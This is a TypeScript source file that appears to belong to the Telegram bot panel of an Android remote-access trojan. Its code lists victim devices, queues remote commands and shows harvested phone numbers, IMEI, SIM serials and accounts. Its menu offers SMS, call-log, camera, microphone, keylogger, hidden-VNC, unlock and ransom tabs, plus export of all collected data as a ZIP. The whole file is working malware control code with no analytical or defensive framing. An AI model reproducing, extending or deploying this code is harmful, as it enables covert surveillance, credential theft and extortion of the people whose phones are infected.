import { HttpError } from '../../shared/errors/index.js';
import type { SessionUser } from '../../shared/types/index.js';
import { listDevices, getDevice, canAccessDevice, deleteDevice } from '../devices/device-service.js';
import { getState } from '../devices/client-repository.js';
import { deleteStates } from '../devices/client-repository.js';
import type { FormattedClient } from '../devices/device-types.js';
import { PAGE_PERMISSIONS } from '../../shared/types/index.js';
import { runDeviceCommand, commandOutcomeMessage } from './command-wait.js';
import { deviceListText, deviceListKeyboard, deviceMenuText, esc, na, fmtBytes, fmtDate, onlineBadge, backTo } from './bot-views.js';
import type { BotContext, Screen } from './bot-context.js';
import type { InlineKeyboard } from './telegram-api.js';

const DEVICE_PAGE_SIZE = 8;

export function listDevicesFor(user: SessionUser): FormattedClient[] {
  return listDevices(user).clients;
}

export function requireDevice(ctx: BotContext, deviceId: string): FormattedClient {
  if (!canAccessDevice(ctx.session.sessionUser, deviceId)) {
    throw new HttpError(403, 'You do not have access to this device');
  }
  return getDevice(ctx.session.sessionUser, deviceId);
}

export function devicesScreen(ctx: BotContext, page: number): Screen {
  const devices = listDevicesFor(ctx.session.sessionUser);
  const pageSize = DEVICE_PAGE_SIZE;
  const totalPages = Math.max(1, Math.ceil(devices.length / pageSize));
  const safePage = Math.min(Math.max(0, page), totalPages - 1);
  const slice = devices.slice(safePage * pageSize, safePage * pageSize + pageSize);
  ctx.state.deviceId = undefined;
  ctx.state.tab = undefined;
  ctx.state.page = safePage;
  return {
    text: deviceListText(slice, safePage, pageSize, devices.length),
    keyboard: deviceListKeyboard(slice, safePage, pageSize, devices.length),
  };
}

const TAB_ORDER = [
  'info',
  'sms',
  'calls',
  'contacts',
  'apps',
  'camera',
  'mic',
  'files',
  'gps',
  'clipboard',
  'notifications',
  'permissions',
  'wifi',
  'keylogger',
  'hvnc',
  'unlock',
  'ransome',
  'fason',
  'downloads',
] as const;

const TAB_LABELS: Record<string, string> = {
  info: 'ℹ️ Info',
  sms: '💬 SMS',
  calls: '📞 Calls',
  contacts: '👥 Contacts',
  apps: '📦 Apps',
  camera: '📷 Camera',
  mic: '🎙️ Mic',
  files: '📁 Files',
  gps: '📍 GPS',
  clipboard: '📋 Clipboard',
  notifications: '🔔 Notifications',
  permissions: '🔐 Permissions',
  wifi: '📶 WiFi',
  keylogger: '⌨️ Keylogger',
  hvnc: '🖥️ HVNC',
  unlock: '🔓 Unlock',
  ransome: '🔒 Ransome',
  fason: '🙈 Fason',
  downloads: '📥 Downloads',
};

export function deviceMenuKeyboard(ctx: BotContext, device: FormattedClient): InlineKeyboard {
  const user = ctx.session.sessionUser;
  const rows: { text: string; callback_data: string }[][] = [];
  const available = TAB_ORDER.filter((tab) => {
    const permission = PAGE_PERMISSIONS[tab];
    return !permission || user.permissions.includes(permission);
  });
  for (let i = 0; i < available.length; i += 3) {
    rows.push(
      available.slice(i, i + 3).map((tab) => ({
        text: TAB_LABELS[tab] ?? tab,
        callback_data: `tab:${tab}:${device.id}:0`,
      })),
    );
  }
  rows.push([{ text: '📤 Export data (ZIP)', callback_data: `export:${device.id}` }]);
  if (user.permissions.includes('device:delete')) {
    rows.push([{ text: '🗑️ Delete device', callback_data: `del:${device.id}` }]);
  }
  rows.push([{ text: '⬅️ My Devices', callback_data: 'devs' }]);
  return { inline_keyboard: rows };
}

export function deviceScreen(ctx: BotContext, deviceId: string): Screen {
  const device = requireDevice(ctx, deviceId);
  ctx.state.deviceId = deviceId;
  ctx.state.tab = undefined;
  return {
    text: deviceMenuText(device),
    keyboard: deviceMenuKeyboard(ctx, device),
  };
}

interface DeviceInfoShape {
  brand?: string;
  model?: string;
  manufacturer?: string;
  androidVersion?: string;
  sdkLevel?: number;
  securityPatch?: string;
  buildId?: string;
  buildFingerprint?: string;
  serial?: string;
  battery?: { level?: number; charging?: boolean; status?: string; temperature?: number; voltage?: number; technology?: string; health?: string };
  memory?: { total?: number; used?: number; free?: number; lowMemory?: boolean };
  storage?: { total?: number; used?: number; free?: number; hasSdCard?: boolean; externalTotal?: number; externalFree?: number };
  network?: { type?: string; subtype?: string; carrier?: string; ipAddress?: string; macAddress?: string; wifi?: { ssid?: string; bssid?: string; rssi?: number; linkSpeed?: number; frequency?: number } };
  screen?: { width?: number; height?: number; densityDpi?: number; density?: number; orientation?: string; refreshRate?: number };
  phone?: { line1Number?: string; imei?: string; networkOperatorName?: string; networkType?: string; simCountryIso?: string; simState?: string; simOperator?: string; simOperatorCode?: string; simSerial?: string };
  system?: { timezone?: string; locale?: string; language?: string; uptime?: number; uptimeFormatted?: string; bootTime?: number; rooted?: boolean; adbEnabled?: boolean; developerMode?: boolean; airplaneMode?: boolean };
  cpu?: { abi?: string; cores?: number; model?: string; maxFreq?: number; minFreq?: number; curFreq?: number };
  gpu?: { version?: string; glEsVersion?: string; renderer?: string; vendor?: string };
  accounts?: Array<{ name?: string; type?: string }>;
  app?: { versionName?: string };
  [key: string]: unknown;
}

const DENIED_TOKENS = new Set(['permission denied', 'unavailable', 'n/a', '']);

function sensitive(value: unknown): string {
  if (value == null) return 'N/A';
  const s = String(value).trim();
  if (DENIED_TOKENS.has(s.toLowerCase())) return 'Permission denied';
  return esc(s);
}

function uptimeLine(info: DeviceInfoShape | null): string {
  const sys = info?.system;
  if (sys?.uptimeFormatted) return sys.uptimeFormatted;
  const seconds = sys?.uptime ?? (sys?.bootTime ? Math.floor(Date.now() / 1000 - sys.bootTime) : null);
  if (!seconds || seconds <= 0) return 'N/A';
  const days = Math.floor(seconds / 86400);
  const hours = Math.floor((seconds % 86400) / 3600);
  const minutes = Math.floor((seconds % 3600) / 60);
  if (days > 0) return `${days}d ${hours}h ${minutes}m`;
  if (hours > 0) return `${hours}h ${minutes}m`;
  return `${minutes}m`;
}

function fmtVoltage(mv: number | null | undefined): string {
  const n = Number(mv);
  if (!Number.isFinite(n) || n <= 0) return '';
  return `${(n / 1000).toFixed(2)}V`;
}

function fmtMhz(mhz: number | null | undefined): string {
  const n = Number(mhz);
  if (!Number.isFinite(n) || n <= 0) return '';
  return `${Math.round(n)} MHz`;
}

function batteryLine(battery: DeviceInfoShape['battery']): string {
  if (!battery) return 'N/A';
  const parts: string[] = [];
  if (battery.level != null) parts.push(`${battery.level}%`);
  if (battery.charging === true) parts.push('charging');
  if (battery.temperature != null) parts.push(`${battery.temperature}°C`);
  const voltage = fmtVoltage(battery.voltage);
  if (voltage) parts.push(voltage);
  if (battery.technology) parts.push(esc(battery.technology));
  if (battery.status && battery.status !== 'unknown') parts.push(esc(battery.status));
  if (battery.health && battery.health !== 'good') parts.push(esc(battery.health));
  return parts.length > 0 ? parts.join(', ') : 'N/A';
}

const INFO_KEYBOARD = (deviceId: string): InlineKeyboard => ({
  inline_keyboard: [
    [{ text: '🔄 Refresh', callback_data: `inforef:${deviceId}` }],
    [{ text: '⬅️ Device', callback_data: `dev:${deviceId}` }],
  ],
});

export async function deviceInfoScreen(ctx: BotContext, deviceId: string, force = false): Promise<Screen> {
  const user = ctx.session.sessionUser;
  const permission = PAGE_PERMISSIONS.info;
  if (!user.permissions.includes(permission)) {
    return { text: `⚠️ Requires the ${permission} permission.` };
  }
  const device = requireDevice(ctx, deviceId);
  let requested = false;
  if (force || !getState<DeviceInfoShape>(deviceId, 'info')) {
    requested = true;
    await runDeviceCommand(user, deviceId, 'device', 'info', {}, 20_000);
  }
  const info = getState<DeviceInfoShape>(deviceId, 'info');
  const meta: string[] = [
    `<b>ℹ️ ${esc(device.deviceModel || device.deviceBrand || device.id.slice(0, 8))}</b>`,
    `${onlineBadge(device.online)}`,
    '',
  ];
  if (!info) {
    const note = requested
      ? commandOutcomeMessage({ ok: false, status: 'queued', summary: null, data: null }, 'Info', 'Device offline. Tap Refresh when it reconnects.', 'No info received yet. Tap Refresh.')
      : 'No info received yet. Tap Refresh.';
    meta.push(note);
    return { text: meta.join('\n'), keyboard: INFO_KEYBOARD(deviceId) };
  }
  const lines: string[] = [];
  const osVersion = info.androidVersion ?? device.deviceVersion;
  if (osVersion) lines.push(`Android: ${esc(osVersion)}${info.sdkLevel ? ` (SDK ${info.sdkLevel})` : ''}`);
  if (info.manufacturer) lines.push(`Manufacturer: ${esc(info.manufacturer)}`);
  if (info.securityPatch) lines.push(`Security patch: ${esc(info.securityPatch)}`);
  if (info.buildId) lines.push(`Build: ${esc(info.buildId)}`);
  const appVersion = info.app?.versionName;
  if (appVersion) lines.push(`App version: ${esc(appVersion)}`);
  lines.push(`Battery: ${batteryLine(info.battery)}`);
  if (info.memory?.total != null) {
    lines.push(`Memory: ${fmtBytes(info.memory.used ?? info.memory.total - (info.memory.free ?? 0))} used of ${fmtBytes(info.memory.total)}${info.memory.lowMemory ? ' (low)' : ''}`);
  }
  if (info.storage?.total != null) {
    const sd = info.storage.hasSdCard && info.storage.externalTotal != null
      ? `, SD ${fmtBytes(info.storage.externalFree)} free of ${fmtBytes(info.storage.externalTotal)}`
      : '';
    lines.push(`Storage: ${fmtBytes(info.storage.used ?? info.storage.total - (info.storage.free ?? 0))} used of ${fmtBytes(info.storage.total)}${sd}`);
  }
  const network = info.network;
  if (network) {
    const type = [network.type, network.subtype].filter(Boolean).join(' ');
    lines.push(`Network: ${type || 'N/A'}${network.carrier ? ` (${esc(network.carrier)})` : ''}`);
    if (network.wifi?.ssid) {
      const wifiParts = [`${network.wifi.rssi != null ? `${network.wifi.rssi} dBm` : ''}`, network.wifi.linkSpeed != null ? `${network.wifi.linkSpeed} Mbps` : '', network.wifi.frequency != null ? `${network.wifi.frequency} MHz` : ''].filter(Boolean);
      lines.push(`WiFi: ${esc(network.wifi.ssid)}${wifiParts.length > 0 ? `, ${wifiParts.join(', ')}` : ''}`);
      if (network.wifi.bssid) lines.push(`BSSID: ${sensitive(network.wifi.bssid)}`);
    }
    if (network.ipAddress || device.ip) lines.push(`IP: ${esc(network.ipAddress || device.ip)}`);
    if (network.macAddress) lines.push(`MAC: ${sensitive(network.macAddress)}`);
  }
  const phone = info.phone;
  if (phone) {
    if (phone.line1Number) lines.push(`Phone: ${sensitive(phone.line1Number)}`);
    if (phone.imei) lines.push(`IMEI: ${sensitive(phone.imei)}`);
    if (phone.simSerial) lines.push(`SIM serial: ${sensitive(phone.simSerial)}`);
    const sim = [phone.simOperator || phone.networkOperatorName, phone.simState, phone.simCountryIso].filter(Boolean).join(', ');
    if (sim) lines.push(`SIM: ${esc(sim)}`);
    if (phone.networkType) lines.push(`Phone network: ${esc(phone.networkType)}`);
  }
  const screen = info.screen;
  if (screen?.width && screen?.height) {
    const dpi = screen.densityDpi ?? screen.density;
    lines.push(`Screen: ${screen.width} × ${screen.height}${dpi ? `, ${dpi} dpi` : ''}${screen.refreshRate ? `, ${screen.refreshRate.toFixed(1)} Hz` : ''}${screen.orientation ? `, ${esc(screen.orientation)}` : ''}`);
  }
  const cpu = info.cpu;
  if (cpu && (cpu.abi || cpu.cores || cpu.model)) {
    const freq = fmtMhz(cpu.maxFreq) || fmtMhz(cpu.curFreq);
    lines.push(`CPU: ${[cpu.abi, cpu.cores ? `${cpu.cores} cores` : '', cpu.model ? esc(cpu.model) : '', freq].filter(Boolean).join(', ')}`);
  }
  const gpu = info.gpu;
  if (gpu && (gpu.renderer || gpu.version || gpu.vendor)) {
    lines.push(`GPU: ${[gpu.renderer || gpu.version, gpu.glEsVersion].filter(Boolean).map((v) => esc(String(v))).join(', ')}`);
  }
  const accounts = Array.isArray(info.accounts) ? info.accounts : [];
  const sys = info.system;
  if (sys) {
    lines.push(`Uptime: ${uptimeLine(info)}`);
    if (sys.timezone || sys.locale || sys.language) {
      lines.push(`Locale: ${[sys.language || sys.locale, sys.timezone].filter(Boolean).join(', ')}`);
    }
    const flags = [
      sys.rooted != null ? `rooted: ${sys.rooted ? 'yes' : 'no'}` : '',
      sys.adbEnabled != null ? `USB debug: ${sys.adbEnabled ? 'on' : 'off'}` : '',
      sys.developerMode != null ? `dev options: ${sys.developerMode ? 'on' : 'off'}` : '',
      sys.airplaneMode != null ? `airplane: ${sys.airplaneMode ? 'on' : 'off'}` : '',
    ].filter(Boolean);
    if (flags.length > 0) lines.push(flags.join(', '));
  }
  if (info.buildFingerprint) lines.push(`Fingerprint: ${esc(info.buildFingerprint)}`);
  if (info.serial) lines.push(`Serial: ${sensitive(info.serial)}`);
  lines.push(`Country: ${na(device.country)}${device.city ? ` / ${na(device.city)}` : ''}`);
  lines.push(`First seen: ${fmtDate(device.firstSeen)}`);
  lines.push(`Last seen: ${fmtDate(device.lastSeen)}`);
  lines.push(`Reconnects: ${na(device.reconnectCount)}`);
  const text = [...meta, ...lines].join('\n');
  if (accounts.length === 0) {
    return { text, keyboard: INFO_KEYBOARD(deviceId) };
  }
  const accountLines = accounts
    .slice(0, 12)
    .map((a) => `- ${esc(na(a.name))} (${esc(na(a.type))})`)
    .join('\n');
  return {
    text: `${text}\n\n<b>👤 Accounts (${accounts.length})</b>\n${accountLines}`,
    keyboard: INFO_KEYBOARD(deviceId),
  };
}

export async function exportDevice(ctx: BotContext, deviceId: string, sendDocument: (data: Buffer, filename: string, caption: string) => Promise<void>): Promise<Screen | null> {
  const user = ctx.session.sessionUser;
  if (!user.permissions.includes('files:download') || !user.permissions.includes('device:view')) {
    return { text: '⚠️ You need the files:download permission to export device data.' };
  }
  const { exportDeviceData } = await import('../devices/device-service.js');
  const { stream, filename } = exportDeviceData(user, deviceId);
  const chunks: Buffer[] = [];
  for await (const chunk of stream) chunks.push(Buffer.isBuffer(chunk) ? chunk : Buffer.from(chunk as string));
  await sendDocument(Buffer.concat(chunks), filename, '📦 Device data export');
  return null;
}

export function deleteDeviceConfirmScreen(ctx: BotContext, deviceId: string): Screen {
  const device = requireDevice(ctx, deviceId);
  const name = device.deviceModel || device.deviceBrand || device.id.slice(0, 8);
  return {
    text: [
      '<b>🗑️ Delete device?</b>',
      '',
      `Device: <b>${esc(name)}</b> (${esc(device.id)})`,
      '',
      'All collected data is removed. This cannot be undone.',
    ].join('\n'),
    keyboard: {
      inline_keyboard: [
        [{ text: '🗑️ Yes, delete it', callback_data: `delyes:${deviceId}` }],
        [{ text: '❌ Cancel', callback_data: `dev:${deviceId}` }],
      ],
    },
  };
}

export function deleteDeviceHandler(ctx: BotContext, deviceId: string): Screen {
  const user = ctx.session.sessionUser;
  if (!user.permissions.includes('device:delete')) {
    return { text: '⚠️ You need the device:delete permission to remove devices.' };
  }
  deleteDevice(user, deviceId);
  deleteStates(deviceId, []);
  return devicesScreen(ctx, 0);
}

export function backToDeviceScreen(deviceId: string): InlineKeyboard {
  return backTo(`dev:${deviceId}` as `dev:${string}`);
}
